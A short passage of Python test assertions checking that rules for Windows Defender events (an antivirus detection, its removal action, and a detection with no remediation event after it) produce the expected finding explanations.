    assert f.count == 1 and "flagged a command run by bash.exe (C:\\x\\bash.exe -c something)" in f.why
    assert "action: Remove (succeeded)" in f.why
    (g,) = by_rule(rules.defender(make_ctx([_def(1116, det)])), "av_detection")
    assert "No remediation event follows" in g.why
